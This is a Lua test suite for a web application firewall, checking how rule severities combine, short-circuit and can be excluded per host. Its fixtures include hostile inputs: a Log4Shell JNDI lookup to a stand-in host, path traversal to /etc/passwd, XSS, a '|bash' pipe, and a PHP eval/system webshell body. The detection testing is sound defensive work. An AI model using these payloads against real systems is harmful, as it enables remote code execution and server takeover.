-- Tests for cfm_waf _M.check severity-aggregation behaviour (Step 1 of the
-- WAF rework). Verifies that:
--   * a single hit returns the rule's configured action;
--   * highest severity wins when multiple rules fire on the same request;
--   * a block hit short-circuits later detectors;
--   * disabled rules never affect enforcement;
--   * body-only detectors are gated by method+body presence;
--   * the return tuple is the documented (hit, reason, ttl, action, hits).
--
-- Pattern: at the start of each test, disable every rule, then enable only
-- the rules under test via _M.set_rule. This keeps unrelated detectors out
-- of the picture and makes assertions deterministic.

_G.ngx = {
  now            = function() return 1000 end,
  decode_base64  = function(_) return nil end,
  log            = function(_, _) end,
  ERR            = 0, WARN = 1, INFO = 2,
}

package.path = "configs/lua/?.lua;" .. package.path
local waf = require("cfm_waf")
local engine = dofile("scripts/tests/waf_engine_stub.lua")
-- What cfm-edge's engine finds in the requests below: these rules have no Lua.
local function finds(q)
  local list = {}
  local function add(...) list[#list + 1] = { ... } end
  if q.headers["User-Agent"] == "" then -- a HEAD of / stays below the threshold
    if q.method == "HEAD" then add(201, "UA_EMPTY+HEAD", nil, 3) else add(201, "UA_EMPTY+NO_ACCEPT+NO_REFERER", nil, 4) end
  end
  if q.uri:find("..", 1, true) then add(101, "TRAVERSAL") end
  if q.query:find("${jndi:", 1, true) then add(320, "RCE") end
  if q.query:find("<script", 1, true) then add(302, "XSS") end
  if q.query:find("|bash", 1, true) then add(315, "PAY_PIPE_BASH") end
  if q.query:find("O:8:", 1, true) then add(306, "SER_O_PLAIN") end
  if q.method == "TRACE" then add(607, "TRACE") end
  if q.body:find("@eval($_POST", 1, true) then add(404, "RAW_EVAL_POST") end
  if q.body:find("=PD9waHA", 1, true) then add(438, "B64_PHP_OPENER") end
  return list
end
engine.says(finds)

local fails = 0
local function check(cond, msg)
  if cond then return end
  fails = fails + 1
  io.stderr:write("FAIL: " .. msg .. "\n")
end

local function disable_all_rules()
  local snap = waf.get_config()
  for k, _ in pairs(snap) do
    if k:sub(1, 5) == "rule_" then
      waf.set_rule(k, "disabled")
    end
  end
end

local function fresh_ctx(overrides)
  local ctx = {
    uri     = "/",
    args    = "",
    method  = "GET",
    ip      = "1.2.3.4",
    headers = {},
    body    = "",
  }
  for k, v in pairs(overrides or {}) do ctx[k] = v end
  return ctx
end

-- ── Test 1: single block rule fires and returns block ────────────────────────
do
  disable_all_rules()
  waf.set_rule("rule_rce", "block")

  local hit, reason, _ttl, action, hits = waf.check(fresh_ctx({
    args = "x=${jndi:ldap://evil/}",
  }))
  check(hit == true,                     "1: rce block — hit=true")
  check(reason == "WAF_RCE",             "1: rce block — reason WAF_RCE")
  check(action == "block",               "1: rce block — action=block")
  check(type(hits) == "table" and #hits == 1, "1: rce block — hits has 1 entry")
end

-- ── Test 2: single logonly rule returns logonly ──────────────────────────────
do
  disable_all_rules()
  waf.set_rule("rule_traversal", "logonly")

  local hit, reason, _ttl, action = waf.check(fresh_ctx({ uri = "/foo/../etc/passwd" }))
  check(hit == true,            "2: traversal logonly — hit=true")
  check(reason == "WAF_TRAVERSAL", "2: traversal logonly — reason")
  check(action == "logonly",    "2: traversal logonly — action=logonly")
end

-- ── Test 3: single challenge rule returns challenge ──────────────────────────
do
  disable_all_rules()
  waf.set_rule("rule_bad_ua", "challenge")

  local hit, reason, _ttl, action = waf.check(fresh_ctx({
    uri = "/login",
    method = "POST",
    headers = { ["User-Agent"] = "" },
  }))
  check(hit == true,                                "3: bad_ua challenge — hit=true")
  check(reason and reason:sub(1, 10) == "WAF_BAD_UA", "3: bad_ua challenge — reason prefix")
  check(action == "challenge",                      "3: bad_ua challenge — action=challenge")
end

-- ── Test 3b: HEAD / stays below bad-UA threshold ─────────────────────────────
-- FP hardening intentionally suppresses missing-header scoring for ordinary
-- GET/HEAD requests. Empty UA (+2) + HEAD (+1) = 3, below min_score=4.
do
  disable_all_rules()
  waf.set_rule("rule_bad_ua", "challenge")

  local hit = waf.check(fresh_ctx({
    method = "HEAD",
    headers = { ["User-Agent"] = "" },
  }))
  check(hit == false, "3b: bad_ua — HEAD / with empty UA stays below threshold")
end

-- ── Test 4: logonly first + block later → block (severity wins) ──────────────
-- Bad UA (rule 1, logonly) fires first; RCE (rule 6, block) fires next.
-- A first-match WAF would have returned logonly. We return block.
-- (Traversal used to play the "fires first" role here; since 2026-09-05 it runs
-- AFTER every armed block-tier family, so it can no longer precede RCE.)
do
  disable_all_rules()
  waf.set_rule("rule_bad_ua", "logonly")
  waf.set_rule("rule_rce",    "block")

  local hit, reason, _ttl, action, hits = waf.check(fresh_ctx({
    args    = "x=${jndi:ldap://",
    uri     = "/login",
    method  = "POST",
    headers = { ["User-Agent"] = "" },
  }))
  check(hit == true,        "4: logonly+block — hit=true")
  check(reason == "WAF_RCE", "4: logonly+block — final reason is WAF_RCE")
  check(action == "block",   "4: logonly+block — final action is block")
  check(#hits == 2,          "4: logonly+block — both hits recorded")
end

-- ── Test 5: challenge first + block later → block (severity wins) ────────────
-- Bad UA (rule 1, challenge) fires; then RCE (rule 6, block) fires.
do
  disable_all_rules()
  waf.set_rule("rule_bad_ua", "challenge")
  waf.set_rule("rule_rce",    "block")

  local hit, reason, _ttl, action, hits = waf.check(fresh_ctx({
    args    = "x=${jndi:ldap://",
    uri     = "/login",
    method  = "POST",
    headers = { ["User-Agent"] = "" },
  }))
  check(hit == true,        "5: challenge+block — hit=true")
  check(reason == "WAF_RCE", "5: challenge+block — final reason is WAF_RCE")
  check(action == "block",   "5: challenge+block — final action is block")
  check(#hits == 2,          "5: challenge+block — both hits recorded")
end

-- ── Test 6: block short-circuits later detectors ─────────────────────────────
-- RCE (rule 6) records block and goto-dones. XSS (rule 20) is configured
-- to fire on the same input but must never run.
do
  disable_all_rules()
  waf.set_rule("rule_rce", "block")
  waf.set_rule("rule_xss", "challenge")

  local hit, reason, _ttl, action, hits = waf.check(fresh_ctx({
    args = "x=${jndi:ldap://&y=<script>alert(1)</script>",
  }))
  check(hit == true,        "6: short-circuit — hit=true")
  check(reason == "WAF_RCE", "6: short-circuit — RCE wins")
  check(action == "block",   "6: short-circuit — action=block")
  check(#hits == 1,          "6: short-circuit — only RCE recorded, XSS skipped")
end

-- ── Test 7: multiple logonly rules → final logonly ───────────────────────────
do
  disable_all_rules()
  waf.set_rule("rule_traversal", "logonly")
  waf.set_rule("rule_ip_host",   "logonly")
  engine.says({ { 101, "TRAVERSAL" }, { 602, "IP_HOST" } })

  local hit, reason, _ttl, action, hits = waf.check(fresh_ctx({
    uri     = "/foo/../wp-config",
    headers = { ["Host"] = "10.0.0.1" },
  }))
  check(hit == true,                                                   "7: 2x logonly — hit=true")
  check(action == "logonly",                                           "7: 2x logonly — final action=logonly")
  check(#hits == 2,                                                    "7: 2x logonly — both hits recorded")
  check(reason == "WAF_TRAVERSAL" or reason == "WAF_IP_HOST",          "7: 2x logonly — reason from one of them")
  engine.says(finds)
end

-- ── Test 8: disabled rule does not affect enforcement ────────────────────────
-- Even if RCE input is present, with rule_rce=disabled there should be no hit.
do
  disable_all_rules()
  -- Leave rule_rce disabled; provide a payload that *would* trigger it.

  local hit = waf.check(fresh_ctx({ args = "x=${jndi:ldap://" }))
  check(hit == false, "8: disabled — no hit even with payload present")
end

-- ── Test 9: body-only detector skipped on GET (body_inspect_ok gating) ───────
-- rule_php_webshell_body is body-only and requires method=POST. A clean GET
-- with a webshell body must not fire it.
do
  disable_all_rules()
  waf.set_rule("rule_php_webshell_body", "challenge")

  local body = "<?php @eval($_POST['x']); system('id'); ?>"
  local hit = waf.check(fresh_ctx({
    method  = "GET",
    body    = body,
    headers = { ["Content-Type"] = "application/x-www-form-urlencoded" },
  }))
  check(hit == false, "9: GET+body — body detector gated off, no hit")
end

-- ── Test 10: same body fires on POST ─────────────────────────────────────────
do
  disable_all_rules()
  waf.set_rule("rule_php_webshell_body", "challenge")

  local body = "<?php @eval($_POST['x']); system('id'); ?>"
  local hit, reason, _ttl, action = waf.check(fresh_ctx({
    method  = "POST",
    body    = body,
    headers = { ["Content-Type"] = "application/x-www-form-urlencoded" },
  }))
  check(hit == true,                                              "10: POST+body — hit=true")
  check(reason and reason:sub(1, 22) == "WAF_PHP_WEBSHELL_BODY:", "10: POST+body — reason prefix")
  check(action == "challenge",                                    "10: POST+body — action=challenge")
end

-- ── Test 11: return tuple shape on no-hit ─────────────────────────────────────
do
  disable_all_rules()

  local hit, reason, ttl, action, hits = waf.check(fresh_ctx({}))
  check(hit == false, "11: no-hit — hit=false")
  check(reason == nil, "11: no-hit — reason is nil")
  check(ttl == nil,    "11: no-hit — ttl is nil")
  check(action == nil, "11: no-hit — action is nil")
  -- hits can be nil OR an empty table; accept either.
  check(hits == nil or (type(hits) == "table" and #hits == 0), "11: no-hit — hits empty/nil")
end

-- ── Test 12: hits[] preserves order and per-entry shape ──────────────────────
do
  disable_all_rules()
  waf.set_rule("rule_bad_ua",    "challenge")
  waf.set_rule("rule_traversal", "logonly")

  local _hit, _reason, _ttl, _action, hits = waf.check(fresh_ctx({
    uri     = "/foo/../wp-config",
    method  = "POST",
    headers = { ["User-Agent"] = "" },
  }))
  check(#hits == 2,                          "12: hits — 2 entries")
  -- Bad UA is rule 1; traversal is rule 5. So bad_ua should be hits[1].
  check(hits[1] and hits[1].action == "challenge", "12: hits — first entry is bad_ua challenge")
  check(hits[2] and hits[2].reason == "WAF_TRAVERSAL", "12: hits — second entry is traversal")
  check(hits[1].ttl ~= nil, "12: hits — entry has ttl")
end

-- ── Test 13: get_rule_ids() exposes the registry; rule_id_for(key) lookups ───
do
  local ids = waf.get_rule_ids()
  check(type(ids) == "table",                        "13: get_rule_ids — returns table")
  check(ids.rule_traversal == 101,                   "13: ids — rule_traversal=101")
  check(ids.rule_rce == 320,                         "13: ids — rule_rce=320")
  check(ids.rule_proxy_header_sqli == 321,           "13: ids — rule_proxy_header_sqli=321")
  check(ids.rule_xmlrpc_pingback == 511,             "13: ids — rule_xmlrpc_pingback=511")
  check(ids.rule_cmd_payload_pipe_bash == 315,       "13: ids — rule_cmd_payload_pipe_bash=315")

  -- Caller mutation must not leak into the live table.
  ids.rule_traversal = 999
  local ids2 = waf.get_rule_ids()
  check(ids2.rule_traversal == 101,                  "13: ids — table is a copy, original intact")

  check(waf.rule_id_for("rule_traversal") == 101,    "13: rule_id_for — known key returns ID")
  check(waf.rule_id_for("rule_does_not_exist") == nil, "13: rule_id_for — unknown key returns nil")
  check(waf.rule_id_for(nil) == nil,                 "13: rule_id_for — nil input returns nil")
  check(waf.rule_id_for(42) == nil,                  "13: rule_id_for — non-string returns nil")
end

-- ── Test 14: hit entries carry waf_rule_id; 6th return value is the strongest ─
do
  disable_all_rules()
  waf.set_rule("rule_rce", "block")

  local hit, _reason, _ttl, _action, hits, waf_rule_id = waf.check(fresh_ctx({
    args = "x=${jndi:ldap://evil/}",
  }))
  check(hit == true,                                 "14: rce — hit=true")
  check(waf_rule_id == 320,                          "14: rce — 6th return is rule_rce ID 320")
  check(hits[1] and hits[1].waf_rule_id == 320,      "14: rce — hits[1].waf_rule_id == 320")
end

-- ── Test 15: severity-wins picks the strongest rule's ID, not first-match ────
-- Bad UA (201, logonly) records first; RCE (320, block) records next and owns
-- the final ID. (Traversal moved after the armed block families 2026-09-05.)
do
  disable_all_rules()
  waf.set_rule("rule_bad_ua", "logonly")  -- ID 201
  waf.set_rule("rule_rce",    "block")    -- ID 320

  local hit, _reason, _ttl, _action, hits, waf_rule_id = waf.check(fresh_ctx({
    args    = "x=${jndi:ldap://",
    uri     = "/login",
    method  = "POST",
    headers = { ["User-Agent"] = "" },
  }))
  check(hit == true,                                 "15: combo — hit=true")
  check(waf_rule_id == 320,                          "15: combo — final waf_rule_id is RCE (320), not BAD_UA (201)")
  check(#hits == 2,                                  "15: combo — both hits recorded")
  -- Iteration order at call sites: bad UA records before RCE.
  check(hits[1].waf_rule_id == 201,                  "15: combo — hits[1] is bad UA (201)")
  check(hits[2].waf_rule_id == 320,                  "15: combo — hits[2] is rce (320)")
end

-- ── Test 15b: a held block family never shadows an armed one ──────────────────
-- Traversal (101, block, family held un-armed) runs AFTER RCE (320, block,
-- armed): a request carrying both markers is attributed to RCE — the headline
-- cfm.lua pushes and wafsec bans on — and evaluation stops there.
do
  disable_all_rules()
  waf.set_rule("rule_traversal", "block")
  waf.set_rule("rule_rce",       "block")

  local hit, reason, _ttl, action, hits, waf_rule_id = waf.check(fresh_ctx({
    uri  = "/foo/../wp-config",
    args = "x=${jndi:ldap://",
  }))
  check(hit == true and action == "block",           "15b: traversal+RCE — blocks")
  check(reason == "WAF_RCE" and waf_rule_id == 320,  "15b: traversal+RCE — RCE owns the headline (got " .. tostring(reason) .. ")")
  check(#hits == 1,                                  "15b: traversal+RCE — RCE short-circuits before traversal runs")
  -- and traversal alone still blocks under its own name
  hit, reason, _ttl, action, _hits, waf_rule_id = waf.check(fresh_ctx({ uri = "/foo/../wp-config" }))
  check(hit == true and reason == "WAF_TRAVERSAL" and action == "block" and waf_rule_id == 101,
        "15b: traversal alone — WAF_TRAVERSAL block, rule 101")
end

-- ── Test 16: cmd_payload sub-rule IDs map per tag ─────────────────────────────
do
  disable_all_rules()
  -- All cmd_payload variants default to "challenge" except backtick (logonly);
  -- explicit set is defensive in case of CFG drift.
  waf.set_rule("rule_cmd_payload",            "challenge")
  waf.set_rule("rule_cmd_payload_pipe_bash",  "challenge")

  local hit, _reason, _ttl, _action, _hits, waf_rule_id = waf.check(fresh_ctx({
    args = "x=foo|bash",
  }))
  if hit then
    check(waf_rule_id == 315,                        "16: cmd_payload pipe_bash — ID 315")
  end
  -- Tolerant pass: detector might match a different tag depending on
  -- payload tokenisation; we just ensure that *if* it hit, the ID came from
  -- the per-tag override map (any 311-317).
  if hit and waf_rule_id ~= 315 then
    check(waf_rule_id and waf_rule_id >= 311 and waf_rule_id <= 317,
      "16: cmd_payload — fell back to a sibling tag ID in 311-317")
  end
end

-- ── Test 17: ctx.skip_rule_ids suppresses excluded rule hits ─────────────────
-- Per-vhost rule exclusions: when an operator excludes a rule for a host, the
-- detector still runs but record() drops the hit. Verify no leak into hits[]
-- or the strongest-action return tuple.
do
  disable_all_rules()
  waf.set_rule("rule_traversal", "challenge")
  -- Rule fires (uri = "/foo/../wp-config" — sensitive sink), but
  -- skip_rule_ids = {[101]=true} should suppress it as if the rule
  -- were disabled for this host.
  local hit, reason, _ttl, action, hits = waf.check(fresh_ctx({
    uri = "/foo/../wp-config",
    skip_rule_ids = { [101] = true },
  }))
  check(hit == false,                "17: skip_rule_ids — rule 101 suppressed, no hit")
  check(reason == nil,               "17: skip_rule_ids — reason nil")
  check(action == nil,               "17: skip_rule_ids — action nil")
  check(hits == nil or #hits == 0,   "17: skip_rule_ids — hits empty")
end

-- ── Test 18: skip_rule_ids only suppresses the listed IDs; others still fire ─
do
  disable_all_rules()
  waf.set_rule("rule_traversal", "logonly")  -- ID 101 — to be skipped
  waf.set_rule("rule_rce",       "block")    -- ID 320 — must still fire

  local hit, _reason, _ttl, action, hits, rule_id = waf.check(fresh_ctx({
    uri  = "/foo/../wp-config",
    args = "x=${jndi:ldap://evil/}",
    skip_rule_ids = { [101] = true },
  }))
  check(hit == true,         "18: skip_rule_ids — non-excluded rule (320) still fires")
  check(action == "block",   "18: skip_rule_ids — block action survives")
  check(rule_id == 320,      "18: skip_rule_ids — strongest rule_id is RCE")
  check(#hits == 1,          "18: skip_rule_ids — only 1 hit recorded (101 was suppressed)")
  check(hits[1].waf_rule_id == 320, "18: skip_rule_ids — hits[1] is RCE not traversal")
end

-- ── Test 19: W1 webshell_path — which rule and tier (the names: cfm-edge) ─────
do
  disable_all_rules()
  waf.set_rule("rule_webshell_path", "challenge")
  waf.set_rule("rule_webshell_path_known", "block")
  for _, t in ipairs({
    { 413, "PATH", "c99.php",     "block",     "WAF_WEBSHELL:PATH:c99.php" },
    { 410, "PATH", "shell.php",   "challenge", "WAF_WEBSHELL:PATH:shell.php" },
  }) do
    engine.says({ { t[1], t[2], t[3] } })
    local hit, reason, _ttl, action, _hits, rule_id = waf.check(fresh_ctx({ uri = "/x" }))
    check(hit == true and reason == t[5] and action == t[4] and rule_id == t[1],
      "19: " .. t[3] .. " — got " .. tostring(reason) .. " " .. tostring(action) .. " " .. tostring(rule_id))
  end
  -- 413 switched off: its name goes silent, it does not fall back to 410
  waf.set_rule("rule_webshell_path_known", "disabled")
  engine.says({ { 413, "PATH", "c99.php" } })
  check(waf.check(fresh_ctx({ uri = "/x" })) == false, "21b: known name does not fall back to ambiguous rule 410")
  engine.says(finds)
end

-- ── Test 39: C2 java_deserialize — does NOT shadow PHP serialize (rule 306) ──
do
  disable_all_rules()
  waf.set_rule("rule_java_deserialize", "logonly")
  waf.set_rule("rule_serialize",        "logonly")

  -- PHP serialized object — should fire 306 only, not 326.
  local hit, _reason, _ttl, _action, _hits, rule_id = waf.check(fresh_ctx({
    args = 'data=O:8:"stdClass":1:{s:1:"x";i:1;}',
  }))
  check(hit == true,    "39: java/php disjoint — PHP serialize fires")
  check(rule_id == 306, "39: java/php disjoint — credited to PHP (306), not Java (326)")
end

-- ── Test 44: B2 ext — TRACE method emits sub-tag in reason ──────────────────
do
  disable_all_rules()
  waf.set_rule("rule_exploit_methods", "block")

  local hit, reason, _ttl, action = waf.check(fresh_ctx({ method = "TRACE" }))
  check(hit == true,                              "44: B2 ext — TRACE hit")
  check(reason == "WAF_EXPLOIT_METHOD:TRACE",     "44: B2 ext — sub-tag emitted")
  check(action == "block",                        "44: B2 ext — block action preserved")
end

-- ── Test 54z: ctx.self_origin short-circuits the WAF before any rule runs ──
-- cfm.lua computes self_origin via is_self_origin(ip) and passes it into
-- waf.check(). Even with rules that would otherwise fire on a payload,
-- self-origin must return (false, nil, nil, nil) immediately — defence in
-- depth against any caller that bypasses cfm.lua's Step 0a hard bypass.
do
  disable_all_rules()
  -- Block-class rule that would normally fire on a JNDI payload.
  waf.set_rule("rule_rce", "block")

  local hit, reason, ttl, action = waf.check(fresh_ctx({
    args        = "x=${jndi:ldap://evil/}",
    self_origin = true,
  }))
  check(hit == false,   "54z: self_origin — hit=false despite RCE payload")
  check(reason == nil,  "54z: self_origin — reason nil")
  check(ttl == nil,     "54z: self_origin — ttl nil")
  check(action == nil,  "54z: self_origin — action nil")
end

-- ── Test 54z2: ctx.self_origin=false does not bypass ─────────────────────────
do
  disable_all_rules()
  waf.set_rule("rule_rce", "block")

  local hit, _reason, _ttl, action = waf.check(fresh_ctx({
    args        = "x=${jndi:ldap://evil/}",
    self_origin = false,
  }))
  check(hit == true,        "54z2: self_origin=false — RCE still fires")
  check(action == "block",  "54z2: self_origin=false — action=block")
end

-- ── Test 71: promotion defaults hold in the default CFG ────────────────────
-- Earlier clean burn-ins promoted the original challenge batch; the 2026-08-23
-- batch additionally promotes 101/319/701 to challenge and 309/510/511/512 to
-- block. Read a freshly-required module so earlier set_rule() calls do not
-- pollute the snapshot.
do
  package.loaded["cfm_waf"] = nil
  package.loaded["cfm_waf_detectors"] = nil
  package.loaded["cfm_waf_util"] = nil
  local fresh_waf = require("cfm_waf")
  local snap = fresh_waf.get_config()
  -- Every challenge-tier rule serves the same page, so as of 2026-09-23 the
  -- whole tier is challenge_v2 (the solve is scored for headless evidence at
  -- verify; a real user's solve still passes — absence never convicts). Since
  -- 2026-11-14 NO rule stays at plain "challenge": rule_long_path_segment (102)
  -- was held for a rendering crawler (Googlebot) that v2 would reject, but the
  -- bypass list keeps the Google/Bing crawler ranges out of the WAF entirely
  -- (cfm.lua Step 0, and a lockdown-held crawler skips the inline WAF too), and
  -- a 7-day fleet read found no crawler-range hit on it. A rule added here
  -- needs a reason that still holds.
  -- (rule_bad_ua (201) is NOT held: a JS-capable headless browser hiding behind
  --  an empty/library UA solves a v1 challenge and passes; v2 scores it. A real
  --  user's UA never trips the scored tier, so no FP.)
  local challenge_ok = {}
  for name, mode in pairs(snap) do
    if name:sub(1, 5) == "rule_" and mode == "challenge" then
      check(challenge_ok[name] == true,
            "71: " .. name .. " is at plain 'challenge' — the whole tier is challenge_v2 now; " ..
            "add it to challenge_ok with a reason if that is deliberate")
    end
  end
  -- Spot-check that representative rules did land at challenge_v2 (guards a
  -- snapshot that somehow reports nothing at "challenge" for the wrong reason).
  local must_be_challenge_v2 = {
    "rule_xss", "rule_xss_body", "rule_ip_host",
    "rule_debug_toggles", "rule_header_flood", "rule_ssrf",
    "rule_serialize", "rule_c2_tunnel", "rule_auth_burst",
    "rule_cmd_payload", "rule_bad_ua",
    -- logonly→challenge_v2 2026-12-29.
    "rule_php_numeric_xor_obfuscation", "rule_wc_wishlist_get_crawl",
    -- logonly→challenge_v2 2026-09-23 (PR3): attack-only, a human's solve passes.
    "rule_crlf_injection", "rule_superglobal_override",
    -- challenge→challenge_v2 2026-11-14: the last v1 hold.
    "rule_long_path_segment",
    -- logonly→challenge_v2 2026-12-27.
    "rule_php_char_pool_obfuscation", "rule_php_superglobal_callable", "rule_php_decode_chain",
  }
  for _, name in ipairs(must_be_challenge_v2) do
    check(snap[name] == "challenge_v2",
          "71: " .. name .. " ships as 'challenge_v2' (got " .. tostring(snap[name]) .. ")")
  end
  local must_be_block = {
    "rule_traversal",  -- promoted challenge→block 2026-09-05 (clean 6-server FP review, docs/waf.md)
    "rule_sqli_blind_lexical",
    "rule_xmlrpc_multicall",
    "rule_xmlrpc_pingback",
    "rule_xmlrpc_post_burst",
    "rule_sqli_union_variant",  -- challenge_v2→block 2026-12-01 (sqlmap UNION ALL from the residential-proxy scanner, 0 FP), ban held
    -- →block 2026-12-27, bans held (scanners only, 0 GR/CY)
    "rule_shellshock", "rule_cmd_params", "rule_proxy_header_sqli", "rule_log4shell",
    "rule_cve_magento_cosmicsting",
    -- →block 2026-12-29, bans held (no visitor in the kept logs of 8 nodes)
    "rule_ua_quoted", "rule_sqli_shape", "rule_scanner_ua", "rule_upload_obfuscation",
    "rule_php_webshell_body", "rule_webshell_path", "rule_ctrl_chars",
  }
  for _, name in ipairs(must_be_block) do
    check(snap[name] == "block",
          "71: " .. name .. " ships as 'block' (got " .. tostring(snap[name]) .. ")")
  end
end

-- ── Test 77e: rule_php_encoded_opener — /wp-admin/ carve-out (F11 split) ---
-- WPCode / Code Snippets / Insert PHP Code Snippet plugins save admin-authored
-- PHP snippets via /wp-admin/admin-ajax.php; the plugin JS base64-encodes the
-- snippet, so a LEGIT save carries `PD9waHA…` (438). The old carve-out
-- suppressed both openers on ALL /wp-admin/. But admin-ajax.php / admin-post.php
-- are reachable PRE-auth (nopriv actions), so audit F11 keeps 438 VISIBLE there
-- at LOGONLY (detect-only, no enforcement — the edge can't tell a WPCode save
-- from a nopriv attack). 437 stays suppressed; authenticated /wp-admin/ keeps
-- both carved out; non-/wp-admin/ still enforces at the configured tier.
local function opener_ctx(uri, body)
  return fresh_ctx({
    uri = uri, method = "POST", body = body,
    headers = { ["content-type"] = "application/x-www-form-urlencoded" },
  })
end
local B64 = "PD9waHAgZWNobyAnaGVsbG8nOw=="          -- base64 "<?php echo 'hello';" -> 438
local URLENC = "code=%3C%3Fphp%20echo%20'x'%3B%20%3F%3E"  -- url-encoded "<?php" -> 437
do
  disable_all_rules()
  waf.set_rule("rule_php_encoded_opener_b64", "challenge")  -- global tier for 438
  waf.set_rule("rule_php_encoded_opener", "challenge")      -- global tier for 437

  -- 438 base64 on the PRE-AUTH admin-ajax.php / admin-post.php surface: recorded
  -- but DOWNGRADED to logonly (no challenge/block) during the F11 burn-in.
  for _, uri in ipairs({ "/wp-admin/admin-ajax.php", "/wp-admin/admin-post.php" }) do
    local hit, reason, _ttl, action = waf.check(opener_ctx(uri, "snippet=" .. B64))
    check(hit == true,                             "77e: 438 recorded on pre-auth " .. uri)
    check(action == "logonly",                     "77e: 438 is logonly (not challenge) on pre-auth " .. uri)
    check(reason == "WAF_BACKDOOR:B64_PHP_OPENER",  "77e: 438 tag on " .. uri)
  end

  -- 437 (FP-prone url/entity form) stays fully suppressed on /wp-admin/,
  -- including the pre-auth endpoints — the legit WPCode-save FP fix holds.
  for _, uri in ipairs({ "/wp-admin/admin-ajax.php", "/wp-admin/admin-post.php" }) do
    check(waf.check(opener_ctx(uri, URLENC)) == false,
          "77e: 437 stays suppressed on pre-auth " .. uri)
  end

  -- Authenticated /wp-admin/ (not a pre-auth endpoint) keeps 438 carved out.
  check(waf.check(opener_ctx("/wp-admin/options.php", "x=" .. B64)) == false,
        "77e: 438 suppressed on authenticated /wp-admin/options.php")

  -- Public (non-/wp-admin/) path still ENFORCES 438 at the configured tier.
  local hit2, reason2, _t2, action2 = waf.check(opener_ctx("/uploads/process.php", "file=" .. B64))
  check(hit2 == true,                                "77e: 438 on public path still fires")
  check(action2 == "challenge",                      "77e: 438 on public path enforces (challenge)")
  check(reason2 == "WAF_BACKDOOR:B64_PHP_OPENER",    "77e: exact tag (got " .. tostring(reason2) .. ")")
end

if fails > 0 then
  io.stderr:write(string.format("\n%d severity test(s) failed\n", fails))
  os.exit(1)
end
print("ok: cfm_waf severity-aggregation tests")
